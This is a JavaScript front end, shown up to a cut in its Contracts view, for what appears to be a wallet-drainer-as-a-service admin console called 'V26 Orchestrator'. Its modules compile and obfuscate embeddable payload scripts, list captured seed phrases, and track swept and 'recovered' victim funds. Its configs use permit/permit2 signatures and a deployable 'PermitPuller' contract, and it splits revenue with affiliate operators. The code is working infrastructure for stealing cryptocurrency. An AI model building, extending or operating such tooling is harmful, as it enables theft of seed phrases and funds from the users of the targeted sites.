'use strict';
/* V26 ORCHESTRATOR — premium Web3 console. Vanilla, offline, wired to /admin/api. */

const state = {
  tab: 'overview', overview: null, feed: [], configs: [], affiliates: [],
  builds: [], chains: [], tenancy: null, session: null,
  dapps: { dapps: [], unlinked: [] },
  compiling: false, compileResult: null, compileStep: -1,
  selectedChain: Number(localStorage.getItem('v26_chain') || 8453),
  strategyOn: JSON.parse(localStorage.getItem('v26_strategies') || '{"eoa":true,"multicall":true,"aa4337":false,"eip7702":false}'),
  feedQuery: '', fields: {}, fieldGroups: [], fieldDefaults: null, funnel: null,
  ops: null,
  bench: null, strategyMethods: [], chainPick: null, fieldDraft: null, pendingBenchScreen: null,
};

/* ── icons (inline SVG, lucide-style) ─────────────────────── */
const P = {
  grid:'M3 3h7v7H3zM14 3h7v7h-7zM14 14h7v7h-7zM3 14h7v7H3z',
  code:'m8 6-5 6 5 6M16 6l5 6-5 6',
  sliders:'M4 21v-7M4 10V3M12 21v-9M12 8V3M20 21v-5M20 12V3M1 14h6M9 8h6M17 16h6',
  network:'M12 2v6M12 16v6M2 12h6M16 12h6M5 5l4 4M15 15l4 4M19 5l-4 4M9 15l-4 4',
  file:'M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8zM14 2v6h6',
  layers:'m12 2 9 5-9 5-9-5 9-5zM3 12l9 5 9-5M3 17l9 5 9-5',
  activity:'M22 12h-4l-3 9L9 3l-3 9H2',
  archive:'M21 8v13H3V8M1 3h22v5H1zM10 12h4',
  users:'M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2M9 11a4 4 0 1 0 0-8 4 4 0 0 0 0 8zM23 21v-2a4 4 0 0 0-3-3.87M16 3.13a4 4 0 0 1 0 7.75',
  zap:'M13 2 3 14h9l-1 8 10-12h-9l1-8z',
  search:'M11 19a8 8 0 1 0 0-16 8 8 0 0 0 0 16zM21 21l-4.3-4.3',
  copy:'M20 9h-9a2 2 0 0 0-2 2v9a2 2 0 0 0 2 2h9a2 2 0 0 0 2-2v-9a2 2 0 0 0-2-2zM5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1',
  ext:'M18 13v6a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2V8a2 2 0 0 1 2-2h6M15 3h6v6M10 14 21 3',
  check:'M20 6 9 17l-5-5',
  x:'M18 6 6 18M6 6l12 12',
  plus:'M12 5v14M5 12h14',
  wallet:'M21 12V7H5a2 2 0 0 1 0-4h14v4M3 5v14a2 2 0 0 0 2 2h16v-5M18 12a2 2 0 0 0 0 4h4v-4z',
  chevron:'m6 9 6 6 6-6',
  bolt:'M13 2 3 14h9l-1 8 10-12h-9l1-8z',
  shield:'M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z',
  clock:'M12 22a10 10 0 1 0 0-20 10 10 0 0 0 0 20zM12 6v6l4 2',
  key:'M21 2l-2 2m-7.61 7.61a5.5 5.5 0 1 1-7.778 7.778 5.5 5.5 0 0 1 7.777-7.777zM15.5 7.5l3 3L22 7l-3-3',
  box:'M21 16V8a2 2 0 0 0-1-1.73l-7-4a2 2 0 0 0-2 0l-7 4A2 2 0 0 0 3 8v8a2 2 0 0 0 1 1.73l7 4a2 2 0 0 0 2 0l7-4A2 2 0 0 0 21 16zM3.27 6.96 12 12l8.73-5.04M12 22.08V12',
  book:'M4 19.5A2.5 2.5 0 0 1 6.5 17H20M4 19.5A2.5 2.5 0 0 0 6.5 22H20V2H6.5A2.5 2.5 0 0 0 4 4.5v15z',
  terminal:'m4 17 6-6-6-6M12 19h8',
};
const icon = (name, s = 18) =>
  `<svg viewBox="0 0 24 24" width="${s}" height="${s}" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"><path d="${P[name] || P.grid}"/></svg>`;

/* token + chain glyphs (color-coded typographic marks, offline) */
const TOKEN = {
  ETH:'#627eea', WETH:'#627eea', BTC:'#f7931a', USDT:'#26a17b', USDC:'#2775ca', DAI:'#f5ac37',
  SOL:'#14f195', BNB:'#f3ba2f', POL:'#8247e5', MATIC:'#8247e5', ARB:'#28a0f0', OP:'#ff0420',
  BASE:'#0052ff', AVAX:'#e84142', LINK:'#2a5ada', UNI:'#ff007a', AAVE:'#b6509e',
};
const GLYPH = { ETH:'Ξ', WETH:'Ξ', BTC:'₿', USDT:'₮', USDC:'$', DAI:'◆', SOL:'◎', BNB:'B', POL:'P', MATIC:'P', ARB:'A', OP:'O', BASE:'B', AVAX:'A', LINK:'L', UNI:'U', AAVE:'A' };
const tokenIcon = (sym, size = 30) => {
  const c = TOKEN[sym] || '#5b6b83', g = GLYPH[sym] || (sym || '?')[0];
  return `<span class="tk" style="--c:${c};width:${size}px;height:${size}px;font-size:${Math.round(size*0.4)}px" title="${sym}">${g}</span>`;
};
const CHAIN_META = {
  1:    { name:'Ethereum', sym:'ETH',  color:'#627eea', explorer:'https://etherscan.io' },
  10:   { name:'Optimism', sym:'OP',   color:'#ff0420', explorer:'https://optimistic.etherscan.io' },
  56:   { name:'BNB Chain',sym:'BNB',  color:'#f3ba2f', explorer:'https://bscscan.com' },
  137:  { name:'Polygon',  sym:'POL',  color:'#8247e5', explorer:'https://polygonscan.com' },
  8453: { name:'Base',     sym:'BASE', color:'#0052ff', explorer:'https://basescan.org' },
  42161:{ name:'Arbitrum', sym:'ARB',  color:'#28a0f0', explorer:'https://arbiscan.io' },
  43114:{ name:'Avalanche',sym:'AVAX', color:'#e84142', explorer:'https://snowtrace.io' },
};
const chainIcon = (id, size = 30) => {
  const m = CHAIN_META[id] || { sym:'?', color:'#5b6b83' };
  return `<span class="tk" style="--c:${m.color};width:${size}px;height:${size}px;font-size:${Math.round(size*0.38)}px" title="${m.name||id}">${m.sym}</span>`;
};

/* ── utilities ─────────────────────────────────────────────── */
const $ = (id) => document.getElementById(id);
const esc = (s) => String(s ?? '').replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;').replace(/"/g,'&quot;');
const usd = (n) => '$' + Number(n || 0).toLocaleString('en-US', { maximumFractionDigits: 2 });
const num = (n) => Number(n || 0).toLocaleString('en-US');
const short = (s, n = 8) => (s ? String(s).slice(0, n) + '…' : '—');
const ago = (ts) => { const s = Math.max(1, Math.floor((Date.now() - ts) / 1000)); return s < 60 ? s + 's' : s < 3600 ? Math.floor(s/60)+'m' : s < 86400 ? Math.floor(s/3600)+'h' : Math.floor(s/86400)+'d'; };

// ?t=<ADMIN_TOKEN> links must keep working for the whole session, so every API
// call re-sends the token from the query (and from sessionStorage after the
// first hop, since navigations to /admin/login drop it).
const TOKEN_KEY = 'wf_admin_t';
const urlToken = new URLSearchParams(location.search).get('t');
if (urlToken) sessionStorage.setItem(TOKEN_KEY, urlToken);
const adminToken = () => urlToken || sessionStorage.getItem(TOKEN_KEY) || '';

async function api(path, opts = {}) {
  const t = adminToken();
  const sep = path.includes('?') ? '&' : '?';
  const url = t ? `${path}${sep}t=${encodeURIComponent(t)}` : path;
  const r = await fetch(url, { credentials: 'same-origin', ...opts });
  if (r.status === 401) { location.href = '/admin/login'; throw new Error('unauthorized'); }
  if (!r.ok) throw new Error(`${path} ${r.status}`);
  const ct = r.headers.get('content-type') || '';
  return ct.includes('json') ? r.json() : r.text();
}
async function safe(fn) { try { return await fn(); } catch (e) { toast(e.message || 'error', 'err'); } }

/* ── toasts ────────────────────────────────────────────────── */
function toast(msg, kind = '') {
  let host = $('toasts');
  if (!host) { host = document.createElement('div'); host.id = 'toasts'; host.className = 'toasts'; document.body.appendChild(host); }
  const t = document.createElement('div');
  t.className = 'toast ' + kind;
  t.innerHTML = `${icon(kind === 'err' ? 'x' : 'check', 16)}<span>${esc(msg)}</span>`;
  host.appendChild(t);
  setTimeout(() => { t.style.opacity = '0'; t.style.transform = 'translateX(20px)'; t.style.transition = '.3s'; setTimeout(() => t.remove(), 300); }, 2600);
}

/* ── modals ────────────────────────────────────────────────── */
function modal(title, body, foot = '') {
  closeModal();
  const ov = document.createElement('div');
  ov.className = 'overlay'; ov.id = 'overlay';
  ov.innerHTML = `<div class="modal"><div class="modal-h"><b>${esc(title)}</b>
    <button class="icon-btn" data-act="close-modal">${icon('x',16)}</button></div>
    <div class="modal-b">${body}</div>${foot ? `<div class="modal-f">${foot}</div>` : ''}</div>`;
  ov.addEventListener('click', (e) => { if (e.target === ov) closeModal(); });
  document.body.appendChild(ov);
}
function closeModal() { $('overlay')?.remove(); }

/* ── data loaders ──────────────────────────────────────────── */
async function loadOverview() { state.overview = await api('/admin/api/overview'); }
async function loadFeed(kind = '') {
  const q = kind ? `?kind=${encodeURIComponent(kind)}` : '';
  state.feed = (await api('/admin/api/feed' + q)).items || [];
}
async function loadConfigs() { state.configs = await api('/admin/api/configs'); }
async function loadAffiliates() { state.affiliates = await api('/admin/api/affiliates'); }
async function loadBuilds() { try { state.builds = await api('/admin/api/builds'); } catch { state.builds = []; } }
async function loadDapps() { try { state.dapps = await api('/admin/api/dapps'); } catch { state.dapps = { dapps: [], unlinked: [] }; } }
async function loadChains() { try { state.chains = (await api('/config')).chains || []; } catch { state.chains = Object.keys(CHAIN_META).map(id => ({ chainId: +id })); } }
async function loadTenancy() { try { state.tenancy = await api('/admin/api/tenancy'); } catch {} }
async function loadSession() { try { state.session = await api('/admin/api/session'); } catch {} }
async function loadFunnel() { try { state.funnel = await api('/admin/api/funnel'); } catch {} render(); }
async function loadStrategies() {
  try {
    const d = await api('/admin/api/strategies');
    state.strategyOn = d.strategies; state.strategyMethods = d.methods;
  } catch {}
}
async function loadNetworks() { try { state.networks = await api('/admin/api/networks'); } catch (e) { state.networks = { chains: [] }; } }
async function loadContracts() { try { state.contracts = await api('/admin/api/contracts'); } catch { state.contracts = { canonical: [], deployed: [] }; } }

async function loadFields() { try { const d = await api('/admin/api/fields'); state.fields=d.fields; state.fieldGroups=d.groups; state.fieldDefaults=d.defaults; } catch {} }

/* ── navigation ────────────────────────────────────────────── */
const MODULES = [
  { id:'overview',  label:'Overview',     icon:'grid',     sub:'Portfolio & network status' },
  { id:'compile',   label:'Compile',      icon:'code',     sub:'Build & ship payloads' },
  { id:'deploy',    label:'Deploy',       icon:'bolt',     sub:'Install script & verify' },
  { id:'dapps',     label:'DApps',        icon:'wallet',   sub:'Every deployed config→payload pair' },
  { id:'configs',   label:'Configurations',icon:'sliders', sub:'Saved build configs' },
  { id:'modals',    label:'Modals',       icon:'box',      sub:'Canonical modal builds' },
  { id:'seeds',     label:'Seeds',        icon:'key',      sub:'Captured phrases' },
  { id:'networks',  label:'Networks',     icon:'network',  sub:'Chains & RPC' },
  { id:'contracts', label:'Contracts',    icon:'file',     sub:'Canonical registry' },
  { id:'strategies',label:'Strategies',   icon:'layers',   sub:'Execution adapters' },
  { id:'feed',      label:'Live Feed',    icon:'activity', sub:'Capture & execution events' },
  { id:'artifacts', label:'Artifacts',    icon:'archive',  sub:'Build outputs' },
  { id:'affiliates',label:'Affiliates',   icon:'users',    sub:'Operators & revenue' },
  { id:'ops',       label:'Operations',   icon:'zap',      sub:'Payouts, splits & alerts' },
  { id:'guides',    label:'Guides',       icon:'book',     sub:'Docs & procedures' },
];

function go(id) { state.tab = id; render(); loadFor(id); }
function loadFor(id) {
  if (id === 'overview') { safe(loadOverview).then(() => safe(loadFeed)).then(() => safe(loadFunnel)).then(render); }
  if (id === 'compile') safe(loadConfigs).then(() => safe(loadBuilds)).then(() => safe(loadFields)).then(render);
  if (id === 'deploy') safe(loadBuilds).then(() => safe(loadConfigs)).then(() => safe(loadFields)).then(render);
  if (id === 'dapps') safe(loadDapps).then(() => safe(loadFields)).then(render);
  if (id === 'configs') safe(loadConfigs).then(() => safe(loadFields)).then(render);
  if (id === 'modals') safe(loadOps).then(() => safe(loadConfigs)).then(() => safe(loadStrategies)).then(render);
  if (id === 'seeds') safe(() => loadFeed('capture')).then(render);
  if (id === 'networks') safe(loadNetworks).then(render);
  if (id === 'contracts') safe(loadContracts).then(render);
  if (id === 'strategies') safe(loadStrategies).then(render);
  if (id === 'artifacts') safe(loadBuilds).then(render);
  if (id === 'feed') safe(loadFeed).then(render);
  if (id === 'affiliates') safe(loadAffiliates).then(render);
  if (id === 'ops') safe(loadOps).then(render);
  if (id === 'guides') safe(loadFields).then(render);
}

/* ── shell ─────────────────────────────────────────────────── */
function render() {
  const mod = MODULES.find(m => m.id === state.tab) || MODULES[0];
  $('app').innerHTML = `
    <div class="shell">
      <aside class="sidebar">
        <div class="brand-row">
          <div class="logo">V26</div>
          <div><div class="brand-name">V26 INFRA</div><div class="brand-sub">Orchestrator</div></div>
        </div>
        <nav class="nav">
          <div class="nav-group">Console</div>
          ${MODULES.slice(0,4).map(navItem).join('')}
          <div class="nav-group">Infrastructure</div>
          ${MODULES.slice(4,8).map(navItem).join('')}
          <div class="nav-group">Revenue</div>
          ${MODULES.slice(8,-1).map(navItem).join('')}
          <div class="nav-group">Reference</div>
          ${MODULES.slice(-1).map(navItem).join('')}
        </nav>
        <div class="side-foot"><span class="dot"></span>operational · ${state.tenancy?.store || 'json'} store</div>
      </aside>
      <div class="main">
        <header class="topbar">
          <div>
            <div class="page-title">${mod.label}</div>
            <div class="page-sub">${mod.sub}</div>
          </div>
          <div class="searchbar" data-act="palette">${icon('search',16)}<span>Search modules…</span><kbd>⌘K</kbd></div>
          <button class="net-btn" data-act="network">${chainIcon(state.selectedChain,18)}<span>${CHAIN_META[state.selectedChain]?.name || 'Network'}</span>${icon('chevron',14)}</button>
          <button class="wallet-btn" data-act="wallet">${icon('wallet',16)}<span>${state.session?.affiliate ? 'Affiliate' : 'Connect'}</span></button>
        </header>
        <main class="content"><div class="view">${viewFor(state.tab)}</div></main>
      </div>
    </div>
    <div class="toasts" id="toasts"></div>`;

  // Not before ops: the busy screen posts a real capture and needs the key.
  if (state.tab === 'modals' && state.ops) {
    state.bench = state.bench || benchFromHash();
    // Mount after the markup exists; requestAnimationFrame keeps the first paint
    // cheap when the view is large.
    requestAnimationFrame(() => benchMount());
  }
}

function navItem(m) {
  return `<div class="nav-item ${state.tab === m.id ? 'active' : ''}" data-nav="${m.id}">${icon(m.icon)}<span>${m.label}</span></div>`;
}
function viewFor(id) { return ({ overview:viewOverview, compile:viewCompile, deploy:viewDeploy, dapps:viewDapps, configs:viewConfigs, modals:viewModals, seeds:viewSeeds, networks:viewNetworks, contracts:viewContracts, strategies:viewStrategies, feed:viewFeed, artifacts:viewArtifacts, affiliates:viewAffiliates, ops:viewOps, guides:viewGuides }[id] || viewOverview)(); }

/* ── sparkline (demo, clearly labelled) ────────────────────── */
function spark(points, color = '#22d3ee') {
  const w = 640, h = 140, max = Math.max(...points), min = Math.min(...points);
  const pts = points.map((v, i) => [(i / (points.length - 1)) * w, h - ((v - min) / (max - min || 1)) * (h - 20) - 10]);
  const line = pts.map((p, i) => (i ? 'L' : 'M') + p[0].toFixed(1) + ' ' + p[1].toFixed(1)).join(' ');
  const area = line + ` L${w} ${h} L0 ${h} Z`;
  return `<svg class="spark" viewBox="0 0 ${w} ${h}" preserveAspectRatio="none">
    <defs><linearGradient id="sparkgrad" x1="0" x2="1"><stop offset="0" stop-color="${color}"/><stop offset="1" stop-color="#8b5cf6"/></linearGradient>
    <linearGradient id="areagrad" x1="0" y1="0" x2="0" y2="1"><stop offset="0" stop-color="${color}" stop-opacity=".5"/><stop offset="1" stop-color="${color}" stop-opacity="0"/></linearGradient></defs>
    <path class="area" d="${area}"/><path class="line" d="${line}"/></svg>`;
}

/* ── OVERVIEW ──────────────────────────────────────────────── */
function viewFunnel() {
  const f = state.funnel;
  if (!f) return '';
  const stages = f.stages || [];
  const max = Math.max(1, ...stages.map(s => s.count));
  return `
    <div class="section-title" style="margin-top:22px">${icon('activity',16)} Conversion funnel <span class="chip">${esc(f.window||'24h')}</span></div>
    <div class="panel"><div class="panel-b">
      ${stages.map((s,i)=>`<div class="fstage">
        <div class="flbl">${esc(s.label)}</div>
        <div class="fbar"><i style="width:${Math.max(2,Math.round(s.count/max*100))}%"></i></div>
        <div class="fnum">${num(s.count)}${i>0?` <span class="muted">${s.rate}%</span>`:''}</div>
      </div>`).join('')}
    </div></div>`;
}

function viewOverview() {
  const o = state.overview;
  if (!o) return `<div class="empty">Loading overview…</div>`;
  const kpi = (l, v, f, cls='') => `<div class="card"><div class="kpi-label">${l}</div><div class="kpi-value">${v}</div><div class="kpi-foot ${cls}">${f}</div></div>`;
  const demoSpark = [12,18,15,26,22,31,28,38,35,46,42,55,50,63,58,72];
  const rows = state.feed.slice(0, 6);
  return `
    <div class="grid g-kpi">
      ${kpi('Recovered · 24h', usd(o.kpi.recoveredUsd24h), `<span class="up">▲ live</span> · sweeper`)}
      ${kpi('Gas · 24h', usd(o.kpi.gasUsd24h), `cost/recovered ${usd(o.kpi.costPerRecoveredUsd)}`)}
      ${kpi('Unswept', num(o.kpi.unsweptCaptures), `<span class="${o.kpi.unsweptCaptures?'down':''}">${o.kpi.unsweptCaptures? 'needs sweep':'clear'}</span>`)}
      ${kpi('Connects · 24h', num(o.kpi.connects24h || 0), 'modal opens')}
      ${kpi('Affiliates', num(o.affiliates), `${o.claims.active} active claims`)}
      ${kpi('Queue', num(o.queue.pending), `<span class="tag">${esc(o.queue.backend)}</span>`)}
    </div>
    <div class="grid g-2" style="margin-top:16px">
      <div class="panel">
        <div class="panel-h"><h3>${icon('activity',16)} Execution Volume</h3><span class="chip demo">DEMO</span></div>
        <div class="panel-b">
          ${spark(demoSpark)}
          <div class="row" style="justify-content:space-between;margin-top:8px">
            <span class="muted" style="font-size:11px">16-week trend · illustrative where services are unconfigured</span>
            <div class="row" style="gap:6px">
              ${['1h','1d','1w','1m'].map((r,i)=>`<span class="tag" style="${i===1?'background:rgba(34,211,238,.16);color:var(--cyan)':''}">${r}</span>`).join('')}
            </div>
          </div>
        </div>
      </div>
      <div class="panel">
        <div class="panel-h"><h3>${icon('network',16)} Network Status</h3><span class="chip live">LIVE</span></div>
        <div class="panel-b">
          <div class="netmap">
            <svg viewBox="0 0 300 200">
              ${[[150,100,60,40],[150,100,240,50],[150,100,70,150],[150,100,235,150],[60,40,240,50],[70,150,235,150]]
                .map(([x1,y1,x2,y2])=>`<line class="lnk" x1="${x1}" y1="${y1}" x2="${x2}" y2="${y2}"/>`).join('')}
              <circle class="node hot" cx="150" cy="100" r="9"/>
              ${[[60,40],[240,50],[70,150],[235,150]].map(([x,y])=>`<circle class="node" cx="${x}" cy="${y}" r="6"/>`).join('')}
            </svg>
          </div>
          <div class="grid" style="grid-template-columns:1fr 1fr;gap:8px;margin-top:10px">
            ${(state.chains.length?state.chains:Object.keys(CHAIN_META).map(id=>({chainId:+id}))).slice(0,4).map(c=>
              `<div class="row" style="gap:8px">${chainIcon(c.chainId,20)}<span style="font-size:12px">${CHAIN_META[c.chainId]?.name||c.chainId}</span><span class="dot" style="margin-left:auto"></span></div>`).join('')}
          </div>
        </div>
      </div>
    </div>
    <div class="grid g-2" style="margin-top:16px">
      <div class="panel">
        <div class="panel-h"><h3>${icon('activity',16)} Recent Activity</h3><button class="btn sm ghost" data-nav="feed">View all</button></div>
        <div class="panel-b" style="padding:0">
          <table class="tbl"><thead><tr><th>Time</th><th>Wallet</th><th>Site</th><th>State</th></tr></thead><tbody>
            ${rows.length ? rows.map(f=>`<tr><td class="mono">${new Date(f.at).toLocaleTimeString()}</td>
              <td class="mono" style="font-size:11px">${esc(short(f.wallet||'', 10))}</td><td>${esc(f.site||'—')}</td>
              <td class="${f.sweepState==='done'?'ok':'pend'}">${esc(f.sweepState)}</td></tr>`).join('')
              : '<tr><td colspan="4" class="empty">no activity yet</td></tr>'}
          </tbody></table>
        </div>
      </div>
      <div class="panel">
        <div class="panel-h"><h3>${icon('shield',16)} Needs Attention</h3><span class="chip">${o.attention.length}</span></div>
        <div class="panel-b">
          ${o.attention.length ? o.attention.map(a=>`<div class="att-row">
            <div class="att-main"><span class="chip ${a.severity==='crit'?'crit':''}">${a.severity}</span>
              <div><b>${esc(a.label)}</b>${a.hint?`<div class="muted" style="font-size:11.5px;margin-top:2px">${esc(a.hint)}</div>`:''}</div></div>
            ${a.act?`<button class="btn sm ghost" data-act="att-go" data-val="${esc(a.act)}">Open</button>`:''}</div>`).join('') : `<div class="empty" style="padding:20px">All clear ✓</div>`}
          <div class="kv" style="margin-top:6px"><span>Tenancy store</span><span class="tag">${state.tenancy?.store || 'json'}</span></div>
        </div>
      </div>
    </div>
    ${viewFunnel()}`;
}

/* ── COMPILE ───────────────────────────────────────────────── */
const STEPS = ['Validate config','Bundle modules','Obfuscate','Pack (XZ→WASM)','Run gates','Write artifact'];
function viewCompile() {
  const opts = state.configs.map(c => `<option value="${esc(c.id)}">${esc(c.name || c.id)}</option>`).join('');
  const r = state.compileResult;
  return `
    <div class="grid g-2">
      <div class="panel">
        <div class="panel-h"><h3>${icon('code',16)} Compilation Workspace</h3><span class="chip">esbuild → pack</span></div>
        <div class="panel-b">
          <div class="field" style="margin-bottom:14px"><label>Configuration</label>
            <select id="cfg-select"><option value="">— inline default —</option>${opts}</select></div>
          <div class="field" style="margin-bottom:16px"><label>Embed access key</label>
            <div class="row"><span class="tag">hard build · baked at compile</span></div></div>
          <button class="btn primary" data-act="compile" ${state.compiling?'disabled':''}>
            ${icon('zap',16)} ${state.compiling?'Compiling…':'Compile payload'}</button>

          <div class="section-title">${icon('clock',16)} Pipeline</div>
          <div class="steps">
            ${STEPS.map((s,i)=>`<div class="step ${state.compiling ? (i<state.compileStep?'done':i===state.compileStep?'active':'') : (r&&!r.error?'done':'')}">
              <div class="bulb">${i<state.compileStep||(r&&!r.error)?'✓':i+1}</div>
              <div><div class="lbl">${s}</div></div></div>`).join('')}
          </div>
        </div>
      </div>
      <div class="panel">
        <div class="panel-h"><h3>${icon('archive',16)} Result</h3></div>
        <div class="panel-b">
          ${r ? (r.error? `<div class="empty" style="color:var(--red)">${esc(r.error)}</div>` : `
            <div class="row" style="gap:10px;margin-bottom:14px">${icon('check',20)}<b style="color:var(--green)">Build complete</b></div>
            <div class="kv"><span>SHA-256</span><span class="mono" style="font-size:11px">${esc(r.sha256)} <button class="icon-btn" style="width:24px;height:24px;display:inline-grid" data-act="copy" data-val="${esc(r.sha256)}">${icon('copy',12)}</button></span></div>
            <div class="kv"><span>Payload</span><span>${num(r.size)} bytes</span></div>
            <div class="kv"><span>Bundle</span><span>${num(r.filesSize)} bytes</span></div>
            <div class="row" style="gap:8px;margin-top:16px">
              <a class="btn sm" href="${esc(r.url)}" target="_blank" rel="noopener">${icon('ext',14)} Open</a>
              <a class="btn sm" href="${esc(r.filesUrl)}">${icon('archive',14)} Bundle .zip</a>
              <button class="btn sm ghost" data-act="copy" data-val="&lt;script src=&quot;${location.origin}${esc(r.url)}&quot;&gt;&lt;/script&gt;">${icon('copy',14)} Embed</button>
            </div>`)
          : `<div class="empty">Pick a config and compile to produce a hash-named payload.</div>`}
        </div>
      </div>
    </div>
    <div class="section-title">${icon('archive',16)} Recent builds</div>
    ${buildsTable()}`;
}
function buildsTable() {
  return `<div class="panel"><div class="panel-b" style="padding:0"><table class="tbl">
    <thead><tr><th>SHA</th><th>Size</th><th>Bundle</th><th>Built</th><th></th></tr></thead><tbody>
    ${state.builds.length ? state.builds.map(b=>`<tr>
      <td class="mono" style="font-size:11px">${esc(short(b.sha256,16))}</td>
      <td>${num(b.size)}</td><td>${num(b.files_size||0)}</td>
      <td class="muted">${b.createdAt?new Date(b.createdAt).toLocaleString():'—'}</td>
      <td style="white-space:nowrap"><a class="btn sm ghost" href="/p/${esc(b.sha256)}.js" target="_blank">open</a>
        <a class="btn sm ghost" href="/files/${esc(b.sha256)}.zip">zip</a></td></tr>`).join('')
      : '<tr><td colspan="5" class="empty">No builds yet</td></tr>'}
    </tbody></table></div></div>`;
}

/* ── CONFIGS ───────────────────────────────────────────────── */
function cfgVal(c, k) {
  const f = state.fields[k] || {};
  return c[k] !== undefined ? c[k] : (state.fieldDefaults ? state.fieldDefaults[k] : f.default);
}
function cfgChips(c) {
  const on = (k) => cfgVal(c, k);
  const chips = [];
  if (on('default_sluice')) chips.push('<span class="chip live">default</span>');
  if (on('seed_sluice')) chips.push(`<span class="chip">seed · ${esc(cfgVal(c,'modal_type'))}</span>`);
  if (on('nonweb3')) chips.push('<span class="chip">non-web3</span>');
  return chips.join(' ') || '<span class="chip">off</span>';
}
function viewConfigs() {
  return `
    <div class="row" style="justify-content:space-between;margin-bottom:16px">
      <span class="muted">${state.configs.length} saved configs</span>
      <button class="btn primary" data-act="new-config">${icon('plus',15)} New config</button>
    </div>
    <div class="grid g-3">
      ${state.configs.length ? state.configs.map(c=>{ const cfg=c.config||{};
        return `<div class="card">
          <div class="row" style="justify-content:space-between"><b>${esc(c.name||'untitled')}</b>${icon('sliders',16)}</div>
          <div class="row" style="gap:6px;flex-wrap:wrap;margin-top:10px">${cfgChips(cfg)}</div>
          <div class="kv" style="margin-top:10px"><span>Seed wallets</span><span>${(cfg.wallets_seed||['metamask']).length}</span></div>
          <div class="kv"><span>Chains</span><span class="row" style="gap:4px">${(cfg.chains||[1,8453]).slice(0,4).map(id=>chainIcon(id,18)).join('')}</span></div>
          <div class="kv"><span>Methods</span><span style="font-size:11px">${(cfg.methods||['permit','permit2']).join(', ')}</span></div>
          <div class="row" style="gap:8px;margin-top:12px">
            <button class="btn sm" data-act="edit-config" data-val="${esc(c.id)}">${icon('sliders',13)} Edit</button>
            <button class="btn sm ghost" data-act="compile-cfg" data-val="${esc(c.id)}">${icon('zap',13)} Compile</button>
            <button class="btn sm ghost" data-act="copy" data-val="${esc(c.id)}">${icon('copy',13)} ID</button>
          </div>
        </div>`; }).join('') : `<div class="empty">No configs yet — create one.</div>`}
    </div>`;
}

/* ── NETWORKS ──────────────────────────────────────────────── */
function viewNetworks() {
  const n = state.networks || { chains: [], operator: {} };
  const rows = n.chains.length ? n.chains : Object.keys(CHAIN_META).map(id => ({
    chainId: +id, name: CHAIN_META[id].name, symbol: CHAIN_META[id].sym, explorer: CHAIN_META[id].explorer,
    rpcOk: null, rpcMs: 0, block: null, puller: '', rpcError: 'not probed',
  }));
  const up = rows.filter(r => r.rpcOk).length;
  const dep = rows.filter(r => r.puller).length;
  return `
    <div class="row" style="justify-content:space-between;margin-bottom:14px">
      <div class="row" style="gap:8px">
        <span class="chip ${up ? 'live' : 'crit'}">${up}/${rows.length} RPC up</span>
        <span class="chip ${dep ? 'live' : 'crit'}">${dep}/${rows.length} puller deployed</span>
      </div>
      <button class="btn sm ghost" data-act="refresh-networks">${icon('activity',14)} Probe now</button>
    </div>
    ${dep === 0 ? `<div class="panel-notice" style="margin-bottom:14px">${icon('shield',15)} No puller anywhere — captures fall back to raw transfers only. Deploy with <code>DEPLOY_KEY=0x… node contracts/deploy/deploy.mjs --contract PermitPuller --chain &lt;id&gt;</code>, then set <code>PULLER_&lt;id&gt;</code> and restart.</div>` : ''}
    <div class="panel"><div class="panel-b" style="padding:0"><table class="tbl">
      <thead><tr><th>Chain</th><th>RPC</th><th>Block</th><th>Puller</th><th>Operator</th><th></th></tr></thead>
      <tbody>${rows.map(r => {
        const bal = n.operator?.[r.chainId];
        const dot = r.rpcOk === null ? 'dotw' : r.rpcOk ? 'dotg' : 'dotr';
        return `<tr>
          <td><div class="row" style="gap:8px">${chainIcon(r.chainId, 20)}<b>${esc(r.name)}</b><div class="muted" style="font-size:11px">${r.chainId}</div></div></td>
          <td><span class="dot ${dot}"></span><span class="muted" style="font-size:11px">${r.rpcOk === null ? 'not probed' : r.rpcOk ? r.rpcMs + 'ms' : esc(r.rpcError || 'fail')}</span></td>
          <td class="mono" style="font-size:11px">${r.block ? num(r.block) : '—'}</td>
          <td>${r.puller ? `<span class="mono" style="font-size:11px">${esc(short(r.puller, 12))}</span>` : '<span class="chip crit">none</span>'}</td>
          <td class="mono" style="font-size:11px">${bal ? Number(bal) / 1e18 > 0 ? (Number(bal) / 1e18).toFixed(4) + ' ' + esc(r.symbol) : '—' : '—'}</td>
          <td class="row" style="gap:6px">
            ${r.explorer ? `<a class="icon-btn" style="width:28px;height:28px" href="${r.explorer}" target="_blank" rel="noopener" title="Explorer">${icon('ext',13)}</a>` : ''}
            <button class="icon-btn" style="width:28px;height:28px" data-act="copy" data-val="PULLER_${r.chainId}=${esc(r.puller)}" title="Copy env line">${icon('copy',13)}</button>
          </td>
        </tr>`;
      }).join('')}</tbody></table></div></div>
    <div class="empty" style="margin-top:14px;text-align:left">Health is probed live (2.5s timeout, 20s cache). Low operator balance on a chain makes its sweeps skip — top it up from Operations.</div>`;
}

/* ── CONTRACTS ─────────────────────────────────────────────── */
function viewContracts() {
  const c = state.contracts || { canonical: [], deployed: [] };
  const byChain = {};
  for (const d of c.deployed) (byChain[d.chainId] ||= []).push(d);
  const chains = Object.keys(byChain).map(Number);
  return `
    <div class="row" style="justify-content:space-between;margin-bottom:14px">
      <span class="muted">${c.deployed.length ? c.deployed.length + ' deployed contract(s)' : 'nothing deployed yet'}</span>
      <div class="row" style="gap:6px">
        <button class="btn sm ghost" data-act="refresh-contracts">${icon('activity',14)} Refresh</button>
        <button class="btn sm" data-act="deploy-help">${icon('bolt',13)} Deploy puller</button>
      </div>
    </div>
    ${chains.length ? chains.map(id => `
      <div class="panel" style="margin-bottom:14px"><div class="panel-h"><h3>${chainIcon(id,18)} ${esc(CHAIN_META[id]?.name || 'Chain ' + id)}</h3><span class="chip live">deployed</span></div>
        <div class="panel-b" style="padding:0"><table class="tbl"><thead><tr><th>Contract</th><th>Address</th><th>Deployed</th><th></th></tr></thead><tbody>
        ${byChain[id].map(d => `<tr>
